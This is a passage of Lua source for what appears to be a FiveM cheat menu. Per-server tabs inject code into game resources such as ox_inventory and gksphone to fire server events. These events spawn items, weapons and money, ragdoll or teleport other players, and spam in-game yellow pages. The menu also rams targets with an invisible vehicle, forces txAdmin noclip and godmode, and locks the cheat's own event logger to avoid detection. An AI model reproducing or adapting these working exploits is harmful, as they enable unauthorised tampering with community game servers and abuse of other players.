            local vehicleName = MachoMenuGetInputbox(InputBoxVehicleName)

            if not vehicleName or vehicleName == "" then
                MachoMenuNotification("Error", "Vehicle name cannot be empty!")
                return
            end

            MachoInjectResource('CL-PoliceGarage', string.format([[ 
                TriggerServerEvent("CL-PoliceGarage:TakeMoney", "cash", 0, "%s", "%s")
            ]], vehicleName, vehicleName, vehicleName))

            MachoMenuNotification("Success", "Vehicle exploit sent! Vehicle: " .. vehicleName)
        end)

        --------------------------
        -- 3. GIVE ITEM (JIM) --
        --------------------------

        MachoMenuText(ValoriaSection, "Item Exploit")
        local InputBoxItemCode = MachoMenuInputbox(ValoriaSection, "Item Code", "e.g. sandwich")
        local InputBoxItemAmount = MachoMenuInputbox(ValoriaSection, "Amount", "e.g. 3")

        MachoMenuButton(ValoriaSection, "Give Item", function()
            local item = MachoMenuGetInputbox(InputBoxItemCode)
            local amount = tonumber(MachoMenuGetInputbox(InputBoxItemAmount)) or 1

            if item ~= "" and amount > 0 then
                MachoInjectResource('drones', string.format([[
                    TriggerServerEvent("Drones:Back", -1, "%s", %d)
                ]], item, amount, item, amount))
            else
                MachoMenuNotification("Error", "Please enter a valid item code and amount!")
            end
        end)

local LenaRoleplayTab = MachoMenuAddTab(MenuWindow, "AriaV")

-- Group: AriaV (Compact area: 300x150, no scrolling needed)
local LenaRoleplaySection = MachoMenuGroup(LenaRoleplayTab, "AriaV", TabSectionWidth, 0, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

-- Inputs: Item Name and Amount
local CodeInputHandle = MachoMenuInputbox(LenaRoleplaySection, "Code Name", "Example: item_code")
local CodeAmountInputHandle = MachoMenuInputbox(LenaRoleplaySection, "Code Amount", "Example: 3")

-- Button: Item Exploit
MachoMenuButton(LenaRoleplaySection, "Item Exploit", function()
    local itemCode = MachoMenuGetInputbox(CodeInputHandle)
    local amount = tonumber(MachoMenuGetInputbox(CodeAmountInputHandle))

    if not itemCode or itemCode == "" then
        MachoMenuNotification("Error", "Please enter a code name!")
        return
    end

    if not amount or amount <= 0 then
        MachoMenuNotification("Error", "Please enter a valid amount!")
        return
    end

    -- Inject with random item selection cz trigger
    MachoInjectResource("ox_inventory", string.format([[
        local itemName = "%s"
        local amount = %d

        amount = tonumber(amount)

        local playerItems = {}

        local items = exports.ox_inventory:Items()
        if not items then
            TriggerEvent('QBCore:Notify', 'ox_inventory:Items() function returned nil. Please check ox_inventory resource.', 'error')
            return
        end

        for itemName, _ in pairs(items) do
            local slots = exports.ox_inventory:GetSlotsWithItem(itemName)
            for i, item in ipairs(slots or {}) do
                if item.count == 1 and i == 1 and string.lower(item.name) ~= itemName then
                    table.insert(playerItems, item.name)
                end 
            end
        end
                    
        if #playerItems == 0 then
            TriggerEvent('QBCore:Notify', 'No items in inventory! Or put 1 item (with amount 1) at the beginning of your slot', 'error')
            return
        end
                    
        local randomItem = playerItems[math.random(1, #playerItems)]
        local data = {
            GiveItem = {
                {
                    Item = itemName,
                    label = "Meth Level 3 - $35000",
                    Count = amount
                }
            },
            RequiredItems = {
                {
                    Item = randomItem,
                    Count = 1
                }
            }
        }
                    
        -- Send only the specified amount to server
        TriggerServerEvent("-other:server:SellItem", data, exports["monitor"]:GetCoreObject().Key)
    ]], itemCode, amount))
    MachoMenuNotification("Success", "Item exploit process sent!")
end)

-- Text input for player ID (Tackle)
local TackleTargetIdInputBoxHandle = MachoMenuInputbox(LenaRoleplaySection, "Target Player ID", "E.g. 123")

-- Tackle Button (with MachoInjectResource)
MachoMenuButton(LenaRoleplaySection, "Ragdoll Player", function()
    local targetId = tonumber(MachoMenuGetInputbox(TackleTargetIdInputBoxHandle))
    if targetId and targetId > 0 then
        MachoInjectResource('monitor', string.format([[ 
            TriggerServerEvent("tackle:server:TacklePlayer", %d) 
        ]], targetId))
        MachoMenuNotification("Lena Roleplay", "Ragdoll process sent! Target ID: " .. targetId)
    else
        MachoMenuNotification("Error", "Please enter a valid player ID!")
    end
end)
        local RenaMenuTab = MachoMenuAddTab(MenuWindow, "Rena Roleplay")
        local RenaSection = MachoMenuGroup(RenaMenuTab, "Rena Roleplay", TabSectionWidth, 0, MenuSize.x - TabSectionWidth + 150, 150)

        MachoMenuText(RenaSection, "Money Exploit")

        DropDownHandle = MachoMenuDropDown(RenaSection, "Drop Down", 
            function(Index)
                if Index == 0 then
                    MachoInjectResource('monitor', [[
                        local data = {
                            probability = { b = 540, a = 380 },
                            type = "weapon",
                            name = "weapon_g17",
                            count = 1,
                            sound = "mystery"
                        }

                        TriggerServerEvent('luckywheel:give', data)
                    ]])
                elseif Index == 2 then
                    MachoInjectResource('monitor', [[
                        TriggerServerEvent('qb-trashsearch:server:searchedTrash', 889090, false, "weapon_bottle")
                    ]])
                elseif Index == 4 then
                    -- No specific action defined for this option
                else
                    MachoMenuNotification("Error", "This option was not found!")
                end
            end, 
            "G17",
            "Bottle",
            "Tosti"
        )
        local TradeTab = MachoMenuAddTab(MenuWindow, "Atlantis Roleplay")
        local TradeSection = MachoMenuGroup(TradeTab, "Atlantis Roleplay Item", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)
    
        -- Item Exploit
        local CodeInputHandle = MachoMenuInputbox(TradeSection, "Code Name", "Example: item_code")
        local CodeAmountInputHandle = MachoMenuInputbox(TradeSection, "Code Amount", "Example: 3")
    
        MachoMenuButton(TradeSection, "Item Exploit", function()
            local itemCode = MachoMenuGetInputbox(CodeInputHandle)
            local amount = tonumber(MachoMenuGetInputbox(CodeAmountInputHandle))
    
            if not itemCode or itemCode == "" then
                MachoMenuNotification("Error", "Please enter a code name!")
                return
            end
    
            if not amount or amount <= 0 then
                MachoMenuNotification("Error", "Please enter a valid amount!")
                return
            end
    
            -- ox_inventory random item selection and data structure creation
            MachoInjectResource("ox_inventory", string.format([[
                local itemName = "%s"
                local amount = %d

                amount = tonumber(amount)

                local playerItems = {}

                local items = exports.ox_inventory:Items()
                if not items then
                    TriggerEvent('QBCore:Notify', 'ox_inventory:Items() function returned nil. Please check ox_inventory resource.', 'error')
                    return
                end

                for itemName, _ in pairs(items) do
                    local slots = exports.ox_inventory:GetSlotsWithItem(itemName)
                    for i, item in ipairs(slots or {}) do
                        if item.count == 1 and i == 1 and string.lower(item.name) ~= itemName then
                            table.insert(playerItems, item.name)
                        end 
                    end
                end
                                
                if #playerItems == 0 then
                    TriggerEvent('QBCore:Notify', 'No items in inventory! Or put 1 item (with amount 1) at the beginning of your slot', 'error')
                    return
                end
                                
                local randomItem = playerItems[math.random(1, #playerItems)]
                local data = {
                    GiveItem = {
                        {
                            Item = itemName,
                            label = "Meth Level 3 - $35000",
                            Count = amount
                        }
                    },
                    RequiredItems = {
                        {
                            Item = randomItem,
                            Count = 1
                        }
                    }
                }
                                
                -- Send only the specified amount to server
                TriggerServerEvent("-other:server:SellItem", data, exports["monitor"]:GetCoreObject().Key)
            ]], itemCode, amount))
        end)

        -- Yellow Pages Inputs
        local NameInputHandle = MachoMenuInputbox(TradeSection, "Name", "Name to appear in yellow pages")
        local PhoneInputHandle = MachoMenuInputbox(TradeSection, "Phone Number", "Example: 123-456-7890")
        local MessageInputHandle = MachoMenuInputbox(TradeSection, "Message", "Text to appear in yellow pages")
        
        -- Yellow Pages Button
        MachoMenuButton(TradeSection, "Send to Yellow Pages", function()
            local name = MachoMenuGetInputbox(NameInputHandle)
            local phone = MachoMenuGetInputbox(PhoneInputHandle)
            local message = MachoMenuGetInputbox(MessageInputHandle)
        
            if not name or name == "" then
                MachoMenuNotification("Error", "Please enter a name!")
                return
            end
        
            if not phone or phone == "" then
                MachoMenuNotification("Error", "Please enter a phone number!")
                return
            end
        
            if not message or message == "" then
                MachoMenuNotification("Error", "Please enter a message!")
                return
            end
        
            -- Yellow Pages Post with MachoInjectResource
            MachoInjectResource("gksphone", string.format([[
                TriggerServerEvent('gksphone:yellow_postPagess', "%s", "%s", "%s", "", "bartender")
            ]], name, phone, message))
            
            MachoMenuNotification("Success", "Sent to yellow pages!")
        end)

        local TradeTab = MachoMenuAddTab(MenuWindow, "XX Gun")
        local TradeSection = MachoMenuGroup(TradeTab, "XX Gun Item", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

        local InputBoxItemCode = MachoMenuInputbox(TradeSection, "Item Code", "e.g. sandwich")
        local InputBoxItemAmount = MachoMenuInputbox(TradeSection, "Amount", "e.g. 3")

        MachoMenuButton(TradeSection, "Give Item", function()
            local item = MachoMenuGetInputbox(InputBoxItemCode)
            local amount = tonumber(MachoMenuGetInputbox(InputBoxItemAmount)) or 1

            if item ~= "" and amount > 0 then
                MachoInjectResource('any', string.format([[
                    local core = exports['monitor']:GetCoreObject()
                    local item = { name = "%s" }
                    local amount = %d
        
                    for i = amount, 1, -1 do
                        TriggerServerEvent('Drones:Back', item, core.Key)
                    end
                ]], item, amount))
            else
                MachoMenuNotification("Error", "Please enter a valid item code and amount!")
            end
        end)

        local TradeTab = MachoMenuAddTab(MenuWindow, "Owl Roleplay")
        local TradeSection = MachoMenuGroup(TradeTab, "Owl Roleplay Item", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)
    
        -- Inputs: Item Name and Amount
        local CodeInputHandle = MachoMenuInputbox(TradeSection, "Code Name", "Example: item_code")
        local CodeAmountInputHandle = MachoMenuInputbox(TradeSection, "Code Amount", "Example: 3")
    
        -- Button: Start Process
        MachoMenuButton(TradeSection, "Item Exploit", function()
            local itemCode = MachoMenuGetInputbox(CodeInputHandle)
            local amount = tonumber(MachoMenuGetInputbox(CodeAmountInputHandle))
    
            if not itemCode or itemCode == "" then
                MachoMenuNotification("Error", "Please enter a code name!")
                return
            end
    
            if not amount or amount <= 0 then
                MachoMenuNotification("Error", "Please enter a valid amount!")
                return
            end
    
            -- t1-rgbcontroller to add item
            MachoInjectResource("t1-rgbcontroller", string.format([[
                TriggerServerEvent('t1-rgbcontroller:sv:AddItem', '%s', %d)
            ]], itemCode, amount))
    
            -- Notification: Process successful
            MachoMenuNotification("Success", string.format("%d %s added!", amount, itemCode))
        end)

-- Input: Target Player ID
local TargetPlayerIdHandle = MachoMenuInputbox(TradeSection, "Target Player ID", "Example: 123")

-- Button: Move Player
MachoMenuButton(TradeSection, "Move Player", function()
    local targetPlayerId = tonumber(MachoMenuGetInputbox(TargetPlayerIdHandle))

    if not targetPlayerId or targetPlayerId <= 0 then
        MachoMenuNotification("Error", "Please enter a valid player ID!")
        return
    end

    -- t1-cr to move player
    MachoInjectResource("t1-cr", string.format([[
        TriggerServerEvent('t1-cr:tasi-target-server', %d)
    ]], targetPlayerId))

    -- Notification: Process successful
    MachoMenuNotification("Success", string.format("Player ID %d moved!", targetPlayerId))
end)

        local TradeTab = MachoMenuAddTab(MenuWindow, "Light Roleplay")
        local TradeSection = MachoMenuGroup(TradeTab, "Light Roleplay Item", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

        -- Inputs: Item Name and Amount
        local CodeInputHandle = MachoMenuInputbox(TradeSection, "Code Name", "Example: item_code")
        local CodeAmountInputHandle = MachoMenuInputbox(TradeSection, "Code Amount", "Example: 3")

        -- Button: Start Process
        MachoMenuButton(TradeSection, "Item Exploit", function()
            local itemCode = MachoMenuGetInputbox(CodeInputHandle)
            local amount = tonumber(MachoMenuGetInputbox(CodeAmountInputHandle))

            if not itemCode or itemCode == "" then
                MachoMenuNotification("Error", "Please enter a code name!")
                return
            end

            if not amount or amount <= 0 then
                MachoMenuNotification("Error", "Please enter a valid amount!")
                return
            end

            -- Inject with random item selection cz trigger
            MachoInjectResource("ox_inventory", string.format([[
                local items = exports.ox_inventory:Items()
                local playerItems = {}
    
                for itemName, _ in pairs(items) do
                    local count = exports.ox_inventory:GetItemCount(itemName)
                    if count and count > 0 then
                        table.insert(playerItems, itemName)
                    end
                end
    
                if #playerItems == 0 then
                    return
                end
    
                local randomItem = playerItems[math.random(1, #playerItems)]
    
                TriggerServerEvent("earth-illegal:server:TradeItem", 
                    json.decode(string.format('{"amount":0,"name":"%%s"}', randomItem)), 
                    json.decode(string.format('{"amount":{"max":%d,"min":%d},"name":"%s"}', %d, %d, "%s")), 
                    json.decode('null')
                )
            ]], amount, amount, itemCode, amount, amount, itemCode))
        end)
        
        -- Yellow Pages Inputs
        local NameInputHandle = MachoMenuInputbox(TradeSection, "Name", "Name to appear in yellow pages")
        local PhoneInputHandle = MachoMenuInputbox(TradeSection, "Phone Number", "Example: 123-456-7890")
        local MessageInputHandle = MachoMenuInputbox(TradeSection, "Message", "Text to appear in yellow pages")
        
        -- Yellow Pages Button
        MachoMenuButton(TradeSection, "Send to Yellow Pages", function()
            local name = MachoMenuGetInputbox(NameInputHandle)
            local phone = MachoMenuGetInputbox(PhoneInputHandle)
            local message = MachoMenuGetInputbox(MessageInputHandle)
        
            if not name or name == "" then
                MachoMenuNotification("Error", "Please enter a name!")
                return
            end
        
            if not phone or phone == "" then
                MachoMenuNotification("Error", "Please enter a phone number!")
                return
            end
        
            if not message or message == "" then
                MachoMenuNotification("Error", "Please enter a message!")
                return
            end
        
            -- Yellow Pages Post with MachoInjectResource
            MachoInjectResource("gksphone", string.format([[
                TriggerServerEvent('gksphone:yellow_postPagess', "%s", "%s", "%s", "", "bartender")
            ]], name, phone, message))
            
            MachoMenuNotification("Success", "Sent to yellow pages!")
        end)

        local ValoriaTab = MachoMenuAddTab(MenuWindow, "Black Roleplay")

        -- Group: Item Exploit (Compact area: 300x150, no scrolling needed)
        local ValoriaSection = MachoMenuGroup(ValoriaTab, "Item Exploit", TabSectionWidth, 0, MenuSize.x - TabSectionWidth + 150, 150)

        -- Item code text box
        local InputBoxItemCode = MachoMenuInputbox(ValoriaSection, "Item Code", "e.g. sandwich")

        -- Amount text box
        local InputBoxItemAmount = MachoMenuInputbox(ValoriaSection, "Amount", "e.g. 3")

        -- Give Item button
        MachoMenuButton(ValoriaSection, "Give Item", function()
            local item = MachoMenuGetInputbox(InputBoxItemCode)
            local amount = tonumber(MachoMenuGetInputbox(InputBoxItemAmount)) or 1

            if item ~= "" and amount > 0 then
                MachoInjectResource('monitor', string.format([[ 
                    TriggerServerEvent("jim-consumables:server:toggleItem", -1, "%s", %d) 
                ]], item, amount, item, amount))
            else
                MachoMenuNotification("Error", "Please enter a valid item code and amount!")
            end
        end)
    else
        
        -- Not a valid server
        MachoMenuNotification("Warning", "We haven't added item exploits for this server, you can report it in a ticket.")
    end
end)

-- Logger control and force render while menu is open
Citizen.CreateThread(function()
    -- Completely lock event logger when menu starts
    MachoLockLogger()
    
    while menu do
        -- Logger control and user notification while menu is open
        if MachoMenuIsOpen(MenuWindow) then
            if MachoGetLoggerState() ~= 0 then
                MachoSetLoggerState(0)
                MachoLockLogger()
                MachoMenuNotification("Error", "Logger cannot be active while using the menu!")
            end
        end
        Citizen.Wait(0)
    end
end)

function ShowGTAStyleInput(title, defaultText, maxInputLength, callback)
    DisplayOnscreenKeyboard(1, title, "", defaultText, "", "", "", maxInputLength)
    while UpdateOnscreenKeyboard() == 0 do
        Wait(0)
    end
    if GetOnscreenKeyboardResult() then
        local input = GetOnscreenKeyboardResult()
        callback(input)
    end
end

-- Function to get the player's server ID by their name
function GetPlayerServerIdByName(playerName)
    local playerServerId = nil
    for i = 0, 255 do
        if NetworkIsPlayerActive(i) then
            local playerId = GetPlayerServerId(i)
            local playerNameServer = GetPlayerName(i)
            if playerNameServer == playerName then
                playerServerId = playerId
                break
            end
        end
    end
    return playerServerId
end

-- Function to spawn a vehicle and ram the player
function RamPlayer(playerServerId)
    local playerId = GetPlayerFromServerId(playerServerId)
    if playerId then
        local targetPed = GetPlayerPed(playerId)
        local targetCoords = GetEntityCoords(targetPed)
        local offset = GetOffsetFromEntityInWorldCoords(targetPed, 0, -2.0, 0)
        local vehModel = "futo" -- Change this to the desired vehicle model

        RequestModel(vehModel)
        while not HasModelLoaded(vehModel) do
            Citizen.Wait(0)
        end

        local vehicle = CreateVehicle(vehModel, offset.x, offset.y, offset.z, GetEntityHeading(targetPed), true, true)
        SetEntityVisible(vehicle, false, true)
        if DoesEntityExist(vehicle) then
            NetworkRequestControlOfEntity(vehicle)
            SetVehicleDoorsLocked(vehicle, 4)
            SetVehicleForwardSpeed(vehicle, 120.0) -- Adjust the speed as needed
        end
    else
        MachoMenuNotification("Error", "Player with ID " .. playerServerId .. " not found.")
    end
end

-- Function to draw text above player's heads
function DrawPlayerServerIds()
    for i = 0, 255 do
        if NetworkIsPlayerActive(i) then
            local playerPed = GetPlayerPed(i)
            local playerServerId = GetPlayerServerId(i)
            local playerCoords = GetEntityCoords(playerPed)

            -- Calculate the world position to draw the text above the player's head
            local x, y, z = table.unpack(playerCoords)
            z = z + 1.0 -- Adjust the height above the player's head

            -- Draw the server ID text
            DrawText3D(x, y, z, tostring(playerServerId))
        end
    end
end

-- Function to draw text in 3D world space
function DrawText3D(x, y, z, text)
    local onScreen, _x, _y = World3dToScreen2d(x, y, z)
    if onScreen then
        SetTextScale(0.35, 0.35)
        SetTextFont(4)
        SetTextProportional(1)
        SetTextColour(255, 255, 255, 215)
        SetTextEntry("STRING")
        SetTextCentre(1)
        AddTextComponentString(text)
        DrawText(_x, _y)
    end
end

-- SHOW ID Main thread
Citizen.CreateThread(function()
    while true do
        Citizen.Wait(0)
        if showID then
            -- Draw server IDs above players
            DrawPlayerServerIds()
        end
    end
end)

-- Create TX Menu Tab
local TXTab = MachoMenuAddTab(MenuWindow, "TX Menu")

-- Group: TX Admin Functions
local TXSection = MachoMenuGroup(TXTab, "TX Admin Functions", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

-- Move TX Admin functions to the new tab
MachoMenuButton(TXSection, "Teleport to Waypoint - Safe", function()
    TriggerEvent("txcl:tpToWaypoint")
end)

MachoMenuButton(TXSection, "Revive - Safe", function()
    TriggerEvent('hospital:client:Revive', PlayerPedId())
end)

local noclipEnabled = false

MachoMenuButton(TXSection, "Tx Noclip", function()
    if noclipEnabled then
        -- Disable noclip
        TriggerEvent('txcl:setPlayerMode', "none")
        noclipEnabled = false
    else
        -- Enable noclip
        TriggerEvent('txcl:setPlayerMode', "noclip", true)
        noclipEnabled = true
    end
end)

MachoMenuButton(TXSection, "Tx Heal", function()
    TriggerEvent('txcl:heal', -1)
end)

MachoMenuButton(TXSection, "Tx Godmode", function()
    if godmodeEnabled then
        -- Disable Godmode
        TriggerEvent('txcl:setPlayerMode', "none")
        godmodeEnabled = false
    else
        -- Enable Godmode
        TriggerEvent('txcl:setPlayerMode', "godmode", true)
        godmodeEnabled = true
    end
end)
